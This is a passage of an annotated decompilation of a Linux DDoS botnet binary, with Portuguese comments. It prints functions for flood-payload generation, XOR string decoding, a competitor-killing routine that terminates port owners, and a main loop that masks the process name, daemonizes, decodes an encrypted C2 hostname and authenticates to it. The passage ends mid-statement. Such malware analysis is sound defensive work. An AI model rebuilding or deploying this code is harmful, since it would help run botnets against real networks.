      for (output_index_or_length = 1; payload_case_or_temporary = (ulong)(output_index_or_length < output_capacity), output_index_or_length < output_capacity && output_index_or_length < 0x30;
          output_index_or_length = output_index_or_length + 1) {
        random_byte = xorshift128_step();
        output_buffer[output_index_or_length] = random_byte;
      }
    }
    break;
  case 3:
    if (0x13 < output_capacity) {
      random_value = xorshift128_step();
      output_buffer[1] = 0;
      random_value = random_value & 0xf | 0xffffffc0;
      payload_case_or_temporary = (ulong)random_value;
      output_buffer[2] = 0;
      output_buffer[3] = 0;
      *output_buffer = (char)random_value;
      output_buffer[4] = 1;
      for (output_index_or_length = 5; output_index_or_length != output_capacity; output_index_or_length = output_index_or_length + 1) {
        payload_case_or_temporary = xorshift128_step();
        output_buffer[output_index_or_length] = (char)payload_case_or_temporary;
      }
    }
    break;
  case 4:
    if (0x18 < output_capacity) {
      *output_buffer = 0xff;
      output_buffer[1] = 0xff;
      output_buffer[2] = 0xff;
      output_buffer[3] = 0xff;
      output_buffer[4] = 0x54;
      source_text = "Source Engine Query";
      output_cursor = output_buffer + 5;
      for (copy_index = 0x13; copy_index != 0; copy_index = copy_index + -1) {
        *output_cursor = *source_text;
        source_text = source_text + 1;
        output_cursor = output_cursor + 1;
      }
    }
    break;
  default:
    for (; payload_case_or_temporary = random_quotient, output_index_or_length != output_capacity; output_index_or_length = output_index_or_length + 1) {
      if (output_index_or_length % 3 == 0) {
        payload_case_or_temporary = xorshift128_step();
        random_quotient = (payload_case_or_temporary & 0xffffffff) / 0x5e;
        output_buffer[output_index_or_length] = (char)((payload_case_or_temporary & 0xffffffff) % 0x5e) + ' ';
      }
      else {
        random_quotient = xorshift128_step();
        output_buffer[output_index_or_length] = (char)random_quotient;
      }
    }
  }
  return payload_case_or_temporary;
}






/* =====================================================================
 * 0x0040aaac — xor_buffer_with_0x59
 * Confiança: CONFIRMED
 * Aplica XOR 0x59 a um buffer.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void xor_buffer_with_0x59(byte *buffer,int buffer_length)

{
  int index;
  
  for (index = 0; index < buffer_length; index = index + 1) {
    *buffer = *buffer ^ 0x59;
    buffer = buffer + 1;
  }
  return;
}






/* =====================================================================
 * 0x0040aabe — get_decoded_string_entry
 * Confiança: CONFIRMED
 * Obtém ponteiro da tabela de strings decodificadas.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined8 get_decoded_string_entry(byte entry_id)

{
  return *(undefined8 *)(&DAT_0053b788 + (ulong)entry_id * 0x18);
}






/* =====================================================================
 * 0x0040ab05 — decode_and_store_string_entry
 * Confiança: CONFIRMED
 * Decodifica uma string por tabela de substituição.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void decode_and_store_string_entry(char *encoded_text,ushort declared_length,byte entry_id)

{
  undefined8 allocated_text;
  long entry_offset_or_table_index;
  long output_index;
  uint entry_index;
  
  entry_index = (uint)entry_id;
  entry_offset_or_table_index = (long)(int)entry_index * 0x18;
  *(ushort *)(&DAT_0053b790 + entry_offset_or_table_index) = declared_length;
  (&DAT_0053b780)[entry_offset_or_table_index] = entry_id;
  allocated_text = FUN_00413b00(declared_length + 1);
  output_index = 0;
  *(undefined8 *)(&DAT_0053b788 + entry_offset_or_table_index) = allocated_text;
  for (; *encoded_text != '\0'; encoded_text = encoded_text + 1) {
    entry_offset_or_table_index = 0;
    do {
      if ((int)*encoded_text == (uint)(byte)(&DAT_00520080)[entry_offset_or_table_index]) {
        *(undefined1 *)(*(long *)(&DAT_0053b788 + (long)(int)entry_index * 0x18) + output_index) =
             (&DAT_005200e0)[entry_offset_or_table_index];
      }
      entry_offset_or_table_index = entry_offset_or_table_index + 1;
    } while (entry_offset_or_table_index != 0x42);
    output_index = output_index + 1;
  }
  *(undefined1 *)(*(long *)(&DAT_0053b788 + (long)(int)entry_index * 0x18) + (long)(int)output_index) = 0;
  return;
}






/* =====================================================================
 * 0x0040ab91 — initialize_decoded_string_table
 * Confiança: CONFIRMED
 * Inicializa caminhos, assinaturas e marcadores internos.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void initialize_decoded_string_table(void)

{
  xor_buffer_with_0x59(&DAT_00520080,0x42);
  xor_buffer_with_0x59(&DAT_005200e0,0x42);
  decode_and_store_string_entry("odxrmxwnkm=xwqhtnethdx=qa",0x19,0);
  decode_and_store_string_entry(&DAT_0041db12,0x13,1);
  decode_and_store_string_entry(&DAT_0041db26,0xe,2);
  decode_and_store_string_entry("@vrwq@",6,3);
  decode_and_store_string_entry("@utvx",5,4);
  decode_and_store_string_entry(&DAT_0041db30,4,5);
  decode_and_store_string_entry("@qwuu",5,6);
  decode_and_store_string_entry(&DAT_0041db48,4,7);
  decode_and_store_string_entry("@ktr@iuv",8,8);
  decode_and_store_string_entry(&DAT_0041db56,4,9);
  decode_and_store_string_entry("vhppt",5,10);
  decode_and_store_string_entry("owdex",5,0xb);
  decode_and_store_string_entry("cmnvmrOaYmnvhde",0xf,0xc);
  decode_and_store_string_entry("xntkm",5,0xd);
  decode_and_store_string_entry("atrimo",6,0xe);
  decode_and_store_string_entry("nwnaei",6,0xf);
  decode_and_store_string_entry("zwnamsmqfhd",0xb,0x10);
  decode_and_store_string_entry("imndmiwd",8,0x11);
  decode_and_store_string_entry("KZUDXF",6,0x12);
  decode_and_store_string_entry("KOUT^@qod$qeh@",0xe,0x13);
  decode_and_store_string_entry("@vrwq@dmi@iqv",0xd,0x14);
  decode_and_store_string_entry("WFT^@^YTTK@8=7",0xe,0x15);
  decode_and_store_string_entry("gq$ciivo^8=7=7",0xe,0x16);
  decode_and_store_string_entry("Swdoh^fwidmi^kmrxhwd^1=9^utom^fb^psqr3333",0x29,0x17);
  decode_and_store_string_entry(&DAT_0041dc0c,3,0x18);
  decode_and_store_string_entry("@iuv@ahnm=nqy",0xd,0x1a);
  return;
}





// WARNING: Globals starting with '_' overlap smaller symbols at the same address


/* =====================================================================
 * 0x0040ae14 — start_competitor_killer
 * Confiança: CONFIRMED
 * Inicia processo dedicado ao killer.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined8 start_competitor_killer(void)

{
  undefined8 uStack_8;
  
  _DAT_00528fa0 = FUN_0040d790();
  if (_DAT_00528fa0 < 1 && _DAT_00528fa0 != -1) {
    do {
      FUN_004151e8(0x3c);
    } while( true );
  }
  return uStack_8;
}






/* =====================================================================
 * 0x0040ae3f — find_and_terminate_tcp_port_owner
 * Confiança: CONFIRMED
 * Resolve inode em /proc/net/tcp e procura o PID proprietário.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void find_and_terminate_tcp_port_owner(uint target_tcp_port)

{
  char saved_character;
  char current_character;
  int proc_net_tcp_fd;
  undefined4 temporary_u32;
  undefined8 decoded_proc_net_tcp_path;
  long temporary_long;
  long copy_index;
  long line_index;
  char *line_cursor;
  int field_length;
  char *source_cursor;
  int field_start;
  char *destination_cursor;
  long inode_length;
  undefined1 proc_directory_buffer [4096];
  undefined1 fd_directory_buffer [4096];
  undefined1 symlink_target_buffer [4096];
  char proc_path_buffer [512];
  char socket_inode_text [512];
  char local_address_field [512];
  char proc_net_tcp_line [256];
  char port_hex_text [24];
  
  decoded_proc_net_tcp_path = get_decoded_string_entry(0x14);
  proc_net_tcp_fd = FUN_0040f049(decoded_proc_net_tcp_path);
  field_length = 0;
  target_tcp_port = target_tcp_port & 0xffff;
  if (proc_net_tcp_fd == -1) {
    return;
  }
  do {
    line_index = (long)(int)target_tcp_port;
    target_tcp_port = (int)target_tcp_port / 0x10;
    copy_index = (long)field_length;
    current_character = (char)(line_index % 0x10);
    if ((int)(line_index % 0x10) < 10) {
      current_character = current_character + '0';
    }
    else {
      current_character = current_character + '7';
    }
    field_length = field_length + 1;
    port_hex_text[copy_index] = current_character;
    current_character = port_hex_text[0];
  } while (field_length != 4 || target_tcp_port != 0);
  port_hex_text[field_length] = '\0';
  saved_character = port_hex_text[2];
  port_hex_text[0] = port_hex_text[3];
  port_hex_text[3] = current_character;
  port_hex_text[2] = port_hex_text[1];
  port_hex_text[1] = saved_character;
  do {
    do {
      line_cursor = proc_net_tcp_line;
      FUN_00412ec0(line_cursor,0,0x100);
      do {
        field_length = FUN_0040ee6b(proc_net_tcp_fd,line_cursor,1);
        if (field_length == 0) goto LAB_0040b203;
        current_character = *line_cursor;
        line_cursor = line_cursor + 1;
      } while (current_character != '\r' && current_character != '\n');
      for (line_index = 0; current_character = proc_net_tcp_line[line_index], current_character != ':' && current_character != '\0'; line_index = line_index + 1) {
      }
    } while (current_character == '\0');
    field_start = (int)line_index + 2;
    line_cursor = proc_net_tcp_line + field_start;
    field_length = field_start;
    while (proc_net_tcp_line[field_length] != ' ' && proc_net_tcp_line[field_length] != '\0') {
      field_length = field_length + 1;
    }
    field_length = field_length - field_start;
    source_cursor = line_cursor;
    destination_cursor = local_address_field;
    for (line_index = (long)field_length; line_index != 0; line_index = line_index + -1) {
      *destination_cursor = *source_cursor;
      source_cursor = source_cursor + 1;
      destination_cursor = destination_cursor + 1;
    }
    local_address_field[field_length] = '\0';
    for (line_index = 0; local_address_field[line_index] != ':' && local_address_field[line_index] != '\0'; line_index = line_index + 1) {
    }
    inode_length = (long)((field_length - (int)line_index) + -1);
    source_cursor = local_address_field + (long)(int)line_index + 1;
    destination_cursor = socket_inode_text;
    for (copy_index = inode_length; copy_index != 0; copy_index = copy_index + -1) {
      *destination_cursor = *source_cursor;
      source_cursor = source_cursor + 1;
      destination_cursor = destination_cursor + 1;
    }
    socket_inode_text[inode_length] = '\0';
    line_index = FUN_0041355c(socket_inode_text);
  } while (line_index == 0);
LAB_0040afd6:
  field_length = 0;
  while( true ) {
    if (*line_cursor == '\0') goto LAB_0040b203;
    if (*line_cursor != ' ') goto code_r0x0040afe6;
    field_length = field_length + 1;
    if (field_length == 8) break;
    line_cursor = line_cursor + 1;
  }
  line_index = 0;
  while (line_cursor[line_index + 3] != ' ' && line_cursor[line_index + 3] != '\0') {
    line_index = line_index + 1;
  }
  field_length = (int)line_index;
  if (field_length != 0) {
    line_cursor = line_cursor + 3;
    source_cursor = proc_path_buffer;
    for (line_index = (long)field_length; line_index != 0; line_index = line_index + -1) {
      *source_cursor = *line_cursor;
      line_cursor = line_cursor + 1;
      source_cursor = source_cursor + 1;
    }
    proc_path_buffer[field_length] = '\0';
    decoded_proc_net_tcp_path = get_decoded_string_entry(3);
    line_index = FUN_00411830(decoded_proc_net_tcp_path);
    if (line_index != 0) {
      while (copy_index = FUN_00411924(line_index), copy_index != 0) {
        if ((byte)(*(char *)(copy_index + 0x13) - 0x30U) < 10) {
          copy_index = copy_index + 0x13;
          FUN_00412ec0(symlink_target_buffer,0,0x1000);
          decoded_proc_net_tcp_path = get_decoded_string_entry(3);
          FUN_00413170(symlink_target_buffer,decoded_proc_net_tcp_path);
          FUN_00412fa0(symlink_target_buffer,copy_index);
          get_decoded_string_entry(0x18);
          FUN_00412fa0(symlink_target_buffer);
          inode_length = FUN_00411830(symlink_target_buffer);
          if (inode_length != 0) {
            while (temporary_long = FUN_00411924(inode_length), temporary_long != 0) {
              if ((byte)(*(char *)(temporary_long + 0x13) - 0x30U) < 10) {
                decoded_proc_net_tcp_path = get_decoded_string_entry(3);
                FUN_00413170(fd_directory_buffer,decoded_proc_net_tcp_path);
                FUN_00412fa0(fd_directory_buffer,copy_index);
                decoded_proc_net_tcp_path = get_decoded_string_entry(0x18);
                FUN_00412fa0(fd_directory_buffer,decoded_proc_net_tcp_path);
                FUN_00412fa0(fd_directory_buffer,&DAT_0041d1cd);
                FUN_00412fa0(fd_directory_buffer,temporary_long + 0x13);
                field_length = FUN_004114c8(fd_directory_buffer,proc_directory_buffer,0xfff);
                if (field_length == -1) break;
                proc_directory_buffer[field_length] = 0;
                temporary_long = FUN_0041355c(proc_directory_buffer);
                if (temporary_long != 0) {
                  temporary_u32 = FUN_00414ea8(copy_index);
                  FUN_004110b0(temporary_u32);
                }
              }
            }
            FUN_004117bc(inode_length);
          }
        }
      }
      FUN_004117bc(line_index);
    }
  }
LAB_0040b203:
  FUN_0040f266(proc_net_tcp_fd);
  return;
code_r0x0040afe6:
  line_cursor = line_cursor + 1;
  goto LAB_0040afd6;
}






/* =====================================================================
 * 0x0040b220 — clear_relay_frame
 * Confiança: CONFIRMED
 * Zera o frame fixo de 0x40d bytes.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void clear_relay_frame(undefined8 relay_frame)

{
  FUN_00412ec0(relay_frame,0,0x40d);
  return;
}





// WARNING: Globals starting with '_' overlap smaller symbols at the same address


/* =====================================================================
 * 0x0040b22c — disconnect_c2_and_schedule_retry
 * Confiança: CONFIRMED
 * Fecha conexão, limpa estado e calcula backoff.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined8 disconnect_c2_and_schedule_retry(void)

{
  ulong random_value;
  undefined8 decompiler_return_artifact;
  
  if (g_c2_socket_fd != -1) {
    FUN_0040f266();
  }
  g_c2_socket_fd = 0xffffffff;
  g_c2_authenticated = 0;
  g_c2_connection_state = 0;
  g_c2_last_attempt_time = FUN_00411720(0);
  if (g_c2_failure_count < 3) {
    random_value = xorshift128_step();
    g_c2_retry_delay_seconds = (int)((random_value & 0xffffffff) % 0x1e) + 0x1e;
  }
  else if (g_c2_failure_count < 10) {
    random_value = xorshift128_step();
    g_c2_retry_delay_seconds = (int)((random_value & 0xffffffff) % 0x3c) + 0x3c;
  }
  else {
    random_value = xorshift128_step();
    g_c2_retry_delay_seconds = (int)((random_value & 0xffffffff) % 300) + 300;
  }
  g_c2_failure_count = g_c2_failure_count + 1;
  return decompiler_return_artifact;
}






/* =====================================================================
 * 0x0040b2c7 — store_relay_u16
 * Confiança: CONFIRMED
 * Escreve campo de 16 bits no relay.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void store_relay_u16(undefined2 *destination,undefined2 value)

{
  *destination = value;
  return;
}






/* =====================================================================
 * 0x0040b2cb — load_relay_u16
 * Confiança: CONFIRMED
 * Lê campo de 16 bits do relay.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined2 load_relay_u16(undefined2 *source)

{
  return *source;
}






/* =====================================================================
 * 0x0040b2d7 — build_authentication_relay
 * Confiança: CONFIRMED
 * Monta o frame de autenticação com identificador/arquitetura.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void build_authentication_relay(undefined1 *relay_frame,char *identifier)

{
  char current_character;
  ushort identifier_length_u16;
  uint identifier_length;
  long remaining_scan_count;
  ulong bytes_to_copy;
  char *source_cursor;
  undefined1 *destination_cursor;
  char identifier_buffer [63];
  undefined1 identifier_terminator;
  undefined2 unused_tail;
  
  unused_tail = 0;
  clear_relay_frame();
  *relay_frame = 2;
  store_relay_u16(relay_frame + 1,0x8000);
  store_relay_u16(relay_frame + 3,0x5a00);
  store_relay_u16(relay_frame + 5,0x5700);
  store_relay_u16(relay_frame + 7,0xc800);
  store_relay_u16(relay_frame + 9,0xf000);
  store_relay_u16(relay_frame + 0xb,0x1e00);
  if ((identifier == (char *)0x0) || (*identifier == '\0')) {
    identifier = "x86_64";
  }
  FUN_00413334(identifier_buffer,identifier,0x3f);
  identifier_terminator = 0;
  remaining_scan_count = -1;
  source_cursor = identifier_buffer;
  do {
    if (remaining_scan_count == 0) break;
    remaining_scan_count = remaining_scan_count + -1;
    current_character = *source_cursor;
    source_cursor = source_cursor + 1;
  } while (current_character != '\0');
  identifier_length = ~(uint)remaining_scan_count - 1;
  identifier_length_u16 = (ushort)identifier_length;
  *(ushort *)(relay_frame + 0xd) = identifier_length_u16 >> 8 | identifier_length_u16 << 8;
  source_cursor = identifier_buffer;
  destination_cursor = relay_frame + 0xf;
  for (bytes_to_copy = (ulong)(identifier_length & 0xffff); bytes_to_copy != 0; bytes_to_copy = bytes_to_copy - 1) {
    *destination_cursor = *source_cursor;
    source_cursor = source_cursor + 1;
    destination_cursor = destination_cursor + 1;
  }
  return;
}





// WARNING: Type propagation algorithm not settling
// WARNING: Globals starting with '_' overlap smaller symbols at the same address


/* =====================================================================
 * 0x0040b3c7 — malware_main
 * Confiança: CONFIRMED
 * Inicialização, autodeleção, masking, killer e loop C2.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined8 malware_main(int argc,long *argv)

{
  char current_character;
  ushort relay_magic_1;
  ushort relay_magic_2;
  ushort relay_magic_3;
  ushort relay_magic_4;
  ushort relay_magic_5;
  ushort relay_magic_6;
  int result_or_socket_fd;
  uint descriptor_flags_or_socket_option;
  undefined8 decoded_string_pointer;
  long io_count_or_index;
  undefined4 *word_cursor;
  int *errno_pointer;
  long current_time_or_result;
  ulong random_or_length;
  long *argv_cursor;
  byte *encrypted_host_cursor;
  byte *decoded_host_cursor;
  char *character_cursor;
  undefined1 incoming_relay_header [5];
  undefined1 incoming_magic_field_3 [2];
  undefined1 incoming_magic_field_4 [2];
  undefined1 incoming_magic_field_5 [2];
  undefined1 incoming_relay_payload [4085];
  undefined1 authentication_relay_frame [1040];
  byte received_relay_header_or_temp [5];
  undefined1 received_magic_field_3 [2];
  undefined1 received_magic_field_4 [2];
  undefined1 received_magic_field_5 [2];
  undefined1 received_magic_field_6 [2];
  undefined1 received_command_payload [1027];
  ulong read_fd_set_storage [16];
  undefined1 blocked_signal_set [128];
  ulong write_fd_set_storage [16];
  undefined4 bot_identifier_words [15];
  undefined1 bot_identifier_terminator;
  undefined1 random_process_name [32];
  undefined2 c2_sockaddr_family_and_port;
  ushort c2_port_storage;
  int resolved_c2_ipv4;
  undefined4 sockaddr_padding_0;
  undefined4 sockaddr_padding_1;
  undefined8 select_timeout_seconds;
  undefined8 select_timeout_microseconds;
  int socket_option_values_or_loop_state [5];
  byte xor_key_or_single_byte_buffer [9];
  long *next_argv;
  
  FUN_00413924(blocked_signal_set);
  FUN_004138dc(blocked_signal_set,2);
  FUN_0041169c(0,blocked_signal_set,0);
  FUN_00410ed4(&DAT_0041d1cd);
  FUN_0041399c(0x11,1);
  FUN_0041399c(1,1);
  word_cursor = bot_identifier_words;
  for (current_time_or_result = 0x10; current_time_or_result != 0; current_time_or_result = current_time_or_result + -1) {
    *word_cursor = 0;
    word_cursor = word_cursor + 1;
  }
  if (argc == 2) {
    random_or_length = 0xffffffffffffffff;
    character_cursor = (char *)argv[1];
    do {
      if (random_or_length == 0) break;
      random_or_length = random_or_length - 1;
      current_character = *character_cursor;
      character_cursor = character_cursor + 1;
    } while (current_character != '\0');
    if (~random_or_length - 1 < 0x40) {
      FUN_00413334(bot_identifier_words,(char *)argv[1],0x3f);
      bot_identifier_terminator = 0;
    }
  }
  g_local_ipv4_address = FUN_0040c3bf();
  initialize_bot_prng();
  initialize_decoded_string_table();
  decoded_string_pointer = get_decoded_string_entry(2);
  result_or_socket_fd = FUN_004114c8(decoded_string_pointer,incoming_relay_header,0xfff);
  if (result_or_socket_fd != -1) {
    FUN_00411a14(incoming_relay_header);
    result_or_socket_fd = FUN_0040f049(incoming_relay_header,0x241,0x1ff);
    if (result_or_socket_fd != -1) {
      FUN_0040f266(result_or_socket_fd);
    }
  }
  result_or_socket_fd = 0;
  argv_cursor = argv;
  while (next_argv = argv_cursor + 1, result_or_socket_fd < argc) {
    random_or_length = 0xffffffffffffffff;
    result_or_socket_fd = result_or_socket_fd + 1;
    character_cursor = (char *)*argv_cursor;
    do {
      if (random_or_length == 0) break;
      random_or_length = random_or_length - 1;
      current_character = *character_cursor;
      character_cursor = character_cursor + 1;
    } while (current_character != '\0');
    random_or_length = ~random_or_length;
    character_cursor = (char *)*argv_cursor;
    while (random_or_length = random_or_length - 1, argv_cursor = next_argv, random_or_length != 0) {
      *character_cursor = '\0';
      character_cursor = character_cursor + 1;
    }
  }
  random_or_length = xorshift128_step();
  result_or_socket_fd = (int)((random_or_length & 0xffffffff) % 5) + 10;
  current_time_or_result = (long)result_or_socket_fd;
  generate_random_process_name(random_process_name,result_or_socket_fd);
  random_process_name[current_time_or_result] = 0;
  FUN_00413334(*argv,random_process_name,current_time_or_result);
  *(undefined1 *)(*argv + current_time_or_result) = 0;
  generate_random_process_name(random_process_name,result_or_socket_fd);
  random_process_name[current_time_or_result] = 0;
  FUN_00411304(0xf,random_process_name);
  result_or_socket_fd = FUN_0040d790();
  if (0 < result_or_socket_fd) {
    return 1;
  }
  FUN_00411674();
  FUN_0040f266(0);
  FUN_0040f266(1);
  FUN_0040f266(2);
  FUN_00415a0c(&LAB_0040b3a2);
  result_or_socket_fd = FUN_0040f049("/dev/null",2);
  if (result_or_socket_fd != -1) {
    FUN_00410f54(result_or_socket_fd,0);
    FUN_00410f54(result_or_socket_fd,1);
    FUN_00410f54(result_or_socket_fd,2);
    if (2 < result_or_socket_fd) {
      FUN_0040f266(result_or_socket_fd);
    }
  }
  start_competitor_killer();
  initialize_attack_handlers();
  FUN_00412ec0(authentication_relay_frame,0,0x40d);
  build_authentication_relay(authentication_relay_frame,bot_identifier_words);
LAB_0040b61d:
  do {
    current_time_or_result = FUN_00411720(0);
    io_count_or_index = 0;
    do {
      read_fd_set_storage[io_count_or_index] = 0;
      io_count_or_index = io_count_or_index + 1;
    } while (io_count_or_index != 0x10);
    io_count_or_index = 0;
    do {
      write_fd_set_storage[io_count_or_index] = 0;
      io_count_or_index = io_count_or_index + 1;
    } while (io_count_or_index != 0x10);
    if ((g_c2_socket_fd == -1) && (g_c2_connection_state == 0)) {
      socket_option_values_or_loop_state[3] = 1;
      socket_option_values_or_loop_state[1] = 1;
      socket_option_values_or_loop_state[0] = 0;
      socket_option_values_or_loop_state[4] = 4;
      io_count_or_index = FUN_00411720(0);
      if ((long)g_c2_retry_delay_seconds <= io_count_or_index - g_c2_last_attempt_time) {
        if (g_c2_hostname_decoded == 0) {
          xor_key_or_single_byte_buffer[0] = 0x42;
          encrypted_host_cursor = &DAT_0041dc50;
          decoded_host_cursor = received_relay_header_or_temp;
          for (io_count_or_index = 0x13; io_count_or_index != 0; io_count_or_index = io_count_or_index + -1) {
            *decoded_host_cursor = *encrypted_host_cursor;
            encrypted_host_cursor = encrypted_host_cursor + 1;
            decoded_host_cursor = decoded_host_cursor + 1;
          }
          for (socket_option_values_or_loop_state[2] = 0; received_relay_header_or_temp[socket_option_values_or_loop_state[2]] != 0; socket_option_values_or_loop_state[2] = socket_option_values_or_loop_state[2] + 1) {
            (&g_decoded_c2_hostname)[socket_option_values_or_loop_state[2]] = received_relay_header_or_temp[socket_option_values_or_loop_state[2]] ^ xor_key_or_single_byte_buffer[0];
          }
          g_c2_hostname_decoded = 1;
          (&g_decoded_c2_hostname)[socket_option_values_or_loop_state[2]] = 0;
        }
        random_or_length = 0xffffffffffffffff;
        character_cursor = &g_decoded_c2_hostname;
        do {
          if (random_or_length == 0) break;
          random_or_length = random_or_length - 1;
          current_character = *character_cursor;
          character_cursor = character_cursor + 1;
        } while (current_character != '\0');
        result_or_socket_fd = FUN_0040c42d(&g_decoded_c2_hostname,~random_or_length - 1 & 0xff,1,~random_or_length - 1);
        if (result_or_socket_fd == 0) {
          g_c2_last_attempt_time = FUN_00411720(0);
          random_or_length = xorshift128_step();
          g_c2_retry_delay_seconds = (int)((random_or_length & 0xffffffff) % 5) + 5;
        }
        else {
          g_c2_socket_fd = FUN_0041388c(2,1,6);
          if (g_c2_socket_fd != -1) {
            FUN_00413748(g_c2_socket_fd,1,4,socket_option_values_or_loop_state,socket_option_values_or_loop_state + 4);
            FUN_00413854(g_c2_socket_fd,1,2,socket_option_values_or_loop_state + 3,4);
            FUN_00413854(g_c2_socket_fd,1,9,socket_option_values_or_loop_state + 1,4);
            sockaddr_padding_0 = 0;
            sockaddr_padding_1 = 0;
            _local_78 = CONCAT22((ushort)g_c2_port_storage >> 8 | (ushort)g_c2_port_storage << 8,2);
            resolved_c2_ipv4 = result_or_socket_fd;
            word_cursor = (undefined4 *)FUN_0040c803(&select_timeout_seconds);
            *word_cursor = 0;
            result_or_socket_fd = FUN_0040ecb8(g_c2_socket_fd,&c2_sockaddr_family_and_port,0x10);
            if (result_or_socket_fd == 0) {
              descriptor_flags_or_socket_option = FUN_0040f1f8(g_c2_socket_fd,3,0);
              FUN_0040f1f8(g_c2_socket_fd,4,descriptor_flags_or_socket_option | 0x800);
              g_c2_connection_state = 2;
              FUN_00412ec0(incoming_relay_header,0,0x40d);
              build_authentication_relay(incoming_relay_header,0);
              FUN_00412e50(received_relay_header_or_temp,incoming_relay_header,0x40d);
              io_count_or_index = FUN_0040eb6a(g_c2_socket_fd,received_relay_header_or_temp,0x40d,0x4000);
              if (io_count_or_index < 1) {
                FUN_0040f266();
                g_c2_socket_fd = -1;
                g_c2_connection_state = 0;
              }
              else {
                g_c2_connection_state = 3;
                g_c2_authenticated = 1;
                g_c2_failure_count = 0;
                g_c2_retry_delay_seconds = 1;
              }
            }
            else {
              FUN_00413748(g_c2_socket_fd,1,4,socket_option_values_or_loop_state,socket_option_values_or_loop_state + 4);
              FUN_0040f266();
              g_c2_socket_fd = -1;
              g_c2_connection_state = 0;
              g_c2_connect_started_time = 0;
            }
            g_c2_last_keepalive_time = FUN_00411720(0);
          }
        }
      }
    }
    random_or_length = xorshift128_step();
    if ((g_c2_connection_state == 3) &&
       ((long)(ulong)((int)((random_or_length & 0xffffffff) % 0x1e) + 0x3c) < current_time_or_result - g_c2_last_keepalive_time)) {
      FUN_00412ec0(incoming_relay_header,0,0x40d);
      clear_relay_frame(incoming_relay_header);
      incoming_relay_header[0] = 0;
      store_relay_u16(incoming_relay_header + 1,0xba22);
      store_relay_u16(incoming_relay_header + 3,0x2415);
      store_relay_u16(incoming_magic_field_3,0x6f1a);
      store_relay_u16(incoming_magic_field_4,0xd404);
      store_relay_u16(incoming_magic_field_5,0x9c1f);
      store_relay_u16(incoming_relay_payload,0x60d);
      io_count_or_index = FUN_0040eb6a(g_c2_socket_fd,incoming_relay_header,0x40d,0x4000);
      if (io_count_or_index < 1) {
        disconnect_c2_and_schedule_retry();
      }
      else {
        g_c2_last_keepalive_time = FUN_00411720(0);
      }
    }
    if (g_c2_socket_fd != -1) {
      if (g_c2_connection_state == 1) {
        if ((g_c2_connect_started_time < 1) || (current_time_or_result - g_c2_connect_started_time < 0x1f)) {
          write_fd_set_storage[(ulong)(long)g_c2_socket_fd >> 6] =
               write_fd_set_storage[(ulong)(long)g_c2_socket_fd >> 6] | 1L << ((byte)g_c2_socket_fd & 0x3f);
          goto LAB_0040bb14;
        }
        disconnect_c2_and_schedule_retry();
        g_c2_connect_started_time = 0;
      }
      else {
        if (1 < g_c2_connection_state) {
          read_fd_set_storage[(ulong)(long)g_c2_socket_fd >> 6] =
               read_fd_set_storage[(ulong)(long)g_c2_socket_fd >> 6] | 1L << ((byte)g_c2_socket_fd & 0x3f);
        }
LAB_0040bb14:
        result_or_socket_fd = -1;
        if (-1 < g_c2_socket_fd) {
          result_or_socket_fd = g_c2_socket_fd;
        }
        select_timeout_microseconds = 0;
        select_timeout_seconds = 1;
        result_or_socket_fd = FUN_004115f4(result_or_socket_fd + 1,read_fd_set_storage,write_fd_set_storage,0,&select_timeout_seconds);
        if (result_or_socket_fd == -1) {
          errno_pointer = (int *)FUN_0040c803();
          if (*errno_pointer != 4) {
            disconnect_c2_and_schedule_retry();
            goto LAB_0040bb6e;
          }
        }
        else if (g_c2_socket_fd != -1) {
          if (((long)write_fd_set_storage[(ulong)(long)g_c2_socket_fd >> 6] >> ((byte)g_c2_socket_fd & 0x3f) & 1U)
              == 0) {
LAB_0040bc6c:
            result_or_socket_fd = g_c2_socket_fd;
            if (((long)read_fd_set_storage[(ulong)(long)g_c2_socket_fd >> 6] >> ((byte)g_c2_socket_fd & 0x3f) & 1U
                ) == 0) goto LAB_0040b61d;
            xor_key_or_single_byte_buffer[0] = 0;
            errno_pointer = (int *)FUN_0040c803();
            *errno_pointer = 0;
            result_or_socket_fd = FUN_0040ec66(result_or_socket_fd,xor_key_or_single_byte_buffer,1);
            if (result_or_socket_fd != 0) {
              if (-1 < result_or_socket_fd) {
                while( true ) {
                  random_or_length = 0;
                  FUN_00412ec0(incoming_relay_header,0,0x40d);
                  FUN_00412ec0(received_relay_header_or_temp,0,0x40d);
                  do {
                    result_or_socket_fd = FUN_0040ec66(g_c2_socket_fd,incoming_relay_header + random_or_length,0x40d - random_or_length);
                    if (result_or_socket_fd < 1) {
                      if ((result_or_socket_fd != -1) || (*errno_pointer != 0xb)) goto LAB_0040bd57;
                      if (random_or_length == 0) goto LAB_0040b61d;
                      FUN_004154e8();
                    }
                    else {
                      random_or_length = random_or_length + (long)result_or_socket_fd;
                    }
                  } while (random_or_length < 0x40d);
                  if (random_or_length != 0x40d) break;
                  FUN_00412e50(received_relay_header_or_temp,incoming_relay_header,0x40d);
                  if (received_relay_header_or_temp[0] == 0) {
                    relay_magic_1 = load_relay_u16(received_relay_header_or_temp + 1);
                    relay_magic_2 = load_relay_u16(received_relay_header_or_temp + 3);
                    relay_magic_3 = load_relay_u16(received_magic_field_3);
                    relay_magic_4 = load_relay_u16(received_magic_field_4);
                    relay_magic_5 = load_relay_u16(received_magic_field_5);
                    relay_magic_6 = load_relay_u16(received_magic_field_6);
                    if ((((ushort)(relay_magic_2 >> 8 | relay_magic_2 << 8) != 0x1524 ||
